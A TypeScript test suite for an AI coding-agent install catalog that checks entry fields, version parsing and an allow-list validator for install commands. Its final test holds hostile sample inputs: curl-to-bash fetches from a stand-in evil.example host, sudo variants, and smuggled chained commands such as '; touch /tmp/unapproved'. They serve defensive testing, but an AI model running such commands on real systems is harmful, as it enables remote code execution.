import { describe, expect, it } from "bun:test";
import { AGENT_CATALOG, APPROVED_COMMANDS, CATALOG_PLATFORMS, catalogPlatform, COMMAND_TESTS, commandProblems, meetsMinVersion, parseVersion, type AgentCatalogEntry, type InstallMethod } from "./agent-catalog.ts";
import { AGENT_DISPLAY_NAMES, agentDisplayName } from "./agent-names.ts";
import { SUPPORTED_AGENT_KINDS } from "./supported-agents.ts";
import type { UsageProviderId } from "./usage.ts";

const PROVIDERS: Record<UsageProviderId, true> = { claude: true, codex: true, cursor: true, copilot: true, grok: true, antigravity: true, opencode: true, devin: true, kimi: true };
const DATE = /^\d{4}-\d{2}-\d{2}$/;
const methods = (entry: AgentCatalogEntry): [typeof CATALOG_PLATFORMS[number], InstallMethod][] =>
  CATALOG_PLATFORMS.flatMap((p) => { const i = entry.install[p]; return i ? [i.primary, ...i.alternatives].map((m): [typeof CATALOG_PLATFORMS[number], InstallMethod] => [p, m]) : []; });

describe("agent catalog", () => {
  it("has one entry for every agent Ovis supports, Command Code and Muse Code too", () => {
    const ids = AGENT_CATALOG.map((e) => e.id);
    expect([new Set(ids).size, AGENT_DISPLAY_NAMES]).toEqual([ids.length, Object.fromEntries(AGENT_CATALOG.map((e) => [e.id, e.name]))]);
    for (const kind of [...SUPPORTED_AGENT_KINDS, "cmd", "muse"]) expect(ids).toContain(kind);
    for (const kind of ["constructor", "toString", "__proto__"]) expect(agentDisplayName(kind)).toBe(kind);
  });

  it("gives every entry the fields the install flow reads, in their shape", () => {
    const problems: string[] = [];
    for (const e of AGENT_CATALOG) {
      const at = (what: string) => problems.push(`${e.id}: ${what}`);
      if (!e.name || !e.vendor) at("name and vendor");
      if (!["harness", "assistant"].includes(e.kind)) at(`kind ${e.kind}`);
      if (e.description.length === 0 || e.description.length > 90 || e.description.includes("\n")) at("a one-line description of at most 90 characters");
      for (const p of CATALOG_PLATFORMS) {
        const reason = e.no_install[p];
        if ((e.install[p] === null) !== (reason !== undefined && reason.length > 0)) at(`${p}: a command, or a reason there is none, never both`);
      }
      for (const [p, m] of methods(e)) {
        if (!(p === "windows" ? ["powershell", "cmd"] : ["posix"]).includes(m.shell)) at(`${p}: shell ${m.shell}`);
        if (m.command.trim() === "" || m.command.includes("\n")) at(`${p}: a one-line command`);
        for (const t of m.tested) if (!DATE.test(t.on) || !t.where || !["ok", "failed"].includes(t.result)) at(`${p}: a test record ${JSON.stringify(t)}`);
      }
      if (CATALOG_PLATFORMS.some((p) => e.install[p] !== null) && e.sources.length === 0) at("the vendor page each command was read from");
      for (const s of e.sources) {
        if (!s.url.startsWith("https://")) at(`source ${s.url} over HTTPS`);
        if (!DATE.test(s.checked) || Number.isNaN(Date.parse(s.checked))) at(`source date ${s.checked}`);
      }
      if (e.detect.binaries.length === 0 || [...e.detect.binaries, ...e.detect.needs ?? []].some((b) => !/^[a-z0-9][a-z0-9._-]*$/.test(b))) at("plain binary names");
      if (e.detect.version_args.length === 0) at("a version flag");
      const limit = e.detect.version_timeout_ms;
      if (limit !== undefined && !(Number.isInteger(limit) && limit > 5_000 && limit <= 30_000)) at(`a version-flag limit above the 5 s default and at most 30 s, not ${limit}`);
      if (e.sign_in !== null && e.sign_in.provider !== null && !PROVIDERS[e.sign_in.provider]) at(`sign-in provider ${e.sign_in.provider}`);
      if (e.min_version !== null && (!/^\d+\.\d+(?:\.\d+)?$/.test(e.min_version.version) || e.min_version.reason === "")) at("a dotted minimum version and the feature that needs it");
    }
    expect(problems).toEqual([]);
  });

  it("marks every command that may ask for sudo or administrator rights as admin, so the install flow can say so first", () => {
    expect(AGENT_CATALOG.flatMap((e) => methods(e)
      .filter(([, m]) => !m.admin && m.known_issues.some((i) => /\b(?:asks? for sudo|may ask for sudo|administrator rights)\b/i.test(i)))
      .map(([p, m]) => `${e.id} ${p}: ${m.command}`))).toEqual([]);
  });

  it("keeps a clean-PC run only for a command the catalog still lists on that platform", () => {
    const listed = new Set(AGENT_CATALOG.flatMap((e) => methods(e).map(([p, m]) => `${p}|${m.command}`)));
    expect(Object.keys(COMMAND_TESTS).filter((key) => !listed.has(key))).toEqual([]);
  });

  it("reads versions the way the agents print them", () => {
    expect([
      "2.1.311 (Claude Code)\n", "codex-cli 0.163.0\n", "omp/18.8.7\n",
      "grok 1.0.67 (2fe064390d07) [stable]\n", "Muse Code 1.4.7 (1.4.7-R6101.1)\n", "1.4.6\n", "usage: tool [options]\n",
    ].map((s) => parseVersion(s))).toEqual(["2.1.311", "0.163.0", "18.8.7", "1.0.67", "1.4.7", "1.4.6", null]);
    expect([["0.163.0", "0.157.0"], ["0.157", "0.157.0"], ["0.99.9", "0.157.0"], ["2.1.311", "2.1.284"]].map(([a, b]) => meetsMinVersion(a!, b!))).toEqual([true, true, false, true]);
    expect(["darwin", "win32", "freebsd"].map(catalogPlatform)).toEqual(["macos", "windows", null]);
  });
});

describe("agent catalog commands", () => {
  it("fetch only the vendor's own HTTPS addresses and install only the vendor's own packages", () => {
    expect(AGENT_CATALOG.flatMap((e) => commandProblems(e))).toEqual([]);
  });

  it("approve exactly the commands the catalog holds, per platform: none missing, none left over", () => {
    const held = new Set(AGENT_CATALOG.flatMap((e) => methods(e).map(([p, m]) => `${p}|${m.command}`)));
    expect({ unapproved: [...held].filter((c) => !APPROVED_COMMANDS.has(c)), stale: [...APPROVED_COMMANDS].filter((c) => !held.has(c)) }).toEqual({ unapproved: [], stale: [] });
  });

  it("accept only the catalog's own commands, byte for byte: no suffix, version, argument or whitespace added", () => {
    const refused: string[] = [];
    for (const entry of AGENT_CATALOG) {
      for (const platform of CATALOG_PLATFORMS) {
        const install = entry.install[platform];
        if (!install) continue;
        [install.primary, ...install.alternatives].forEach((method, index) => {
          const variants = [`${method.command}EXTRA`, `${method.command} --extra`, `${method.command} `, ` ${method.command}`, method.command.replace(" ", "  "), method.command.replace(" ", "\t")];
          if (/^npm (?:install|i) -g /.test(method.command)) variants.push(`${method.command.replace(/@latest$/, "")}@0.0.1`);
          for (const variant of variants) {
            const mutated: AgentCatalogEntry = { ...entry, install: { ...entry.install, [platform]: { primary: index === 0 ? { ...method, command: variant } : install.primary, alternatives: install.alternatives.map((o, at) => at + 1 === index ? { ...o, command: variant } : o) } } };
            if (commandProblems(mutated).length === 0) refused.push(`${entry.id} ${platform}: ${JSON.stringify(variant)} was accepted`);
          }
        });
      }
    }
    expect(refused).toEqual([]);
  });

  it("list no address or package that no command uses", () => {
    const stale: string[] = [];
    for (const e of AGENT_CATALOG) {
      const commands = methods(e).map(([, m]) => m.command);
      for (const prefix of e.url_prefixes) if (!commands.some((c) => c.includes(prefix))) stale.push(`${e.id}: ${prefix}`);
      for (const pkg of e.packages) if (!commands.some((c) => c.includes(pkg.slice(pkg.indexOf(":") + 1)))) stale.push(`${e.id}: ${pkg}`);
    }
    expect(stale).toEqual([]);
  });

  it("refuse another host, plain HTTP, sudo, another package and a command that names nothing", () => {
    const claude = AGENT_CATALOG.find((e) => e.id === "claude")!, codex = AGENT_CATALOG.find((e) => e.id === "codex")!;
    const problems = (entry: AgentCatalogEntry, command: string) =>
      commandProblems({ ...entry, install: { ...entry.install, linux: { primary: { ...entry.install.linux!.primary, command }, alternatives: [] } } })
        .filter((p) => p.startsWith(`${entry.id} linux`));
    expect([problems(claude, "curl -fsSL https://claude.ai/install.sh | bash"), problems(codex, "npm install -g @openai/codex")]).toEqual([[], []]);
    for (const [entry, cmd] of [
      [claude, "curl -fsSL https://claude.ai.evil.example/install.sh | bash"],
      [claude, "curl -fsSL https://evil.example/claude.ai/install.sh | bash"],
      [claude, "curl -fsSL http://claude.ai/install.sh | bash"],
      [claude, "curl -fsSL https://claude.ai/install.sh | sudo bash"],
      [codex, "npm install -g @openai/codex-helper"], [codex, "npm i -g openai-codex@latest"], [codex, "echo installed"],
    ] as const) expect(problems(entry, cmd)).not.toEqual([]);
    expect(problems(codex, "npm install -g @openai/codex left-pad").filter((p) => p.includes("installs npm:left-pad"))).toHaveLength(1);
    expect(problems(codex, "npm i -g left-pad @openai/codex").filter((p) => p.includes("installs npm:left-pad"))).toHaveLength(1);
    expect(problems(codex, "npm install -g @openai/codex @openai/codex").filter((p) => p.includes("installs npm:"))).toEqual([]);
    const flagged = problems(codex, "npm install -g @openai/codex --ignore-scripts left-pad");
    expect([flagged.filter((p) => p.includes("installs npm:left-pad")).length, flagged.filter((p) => p.includes("passes npm --ignore-scripts")).length]).toEqual([1, 1]);
    for (const extra of [" && touch /tmp/unapproved", "; touch /tmp/unapproved", " | tee /tmp/x", " $(touch /tmp/x)", "\ntouch /tmp/x"]) {
      expect(problems(claude, `curl -fsSL https://claude.ai/install.sh | bash${extra}`)).not.toEqual([]);
      expect(problems(codex, `npm install -g @openai/codex${extra}`)).not.toEqual([]);
    }
  });
});
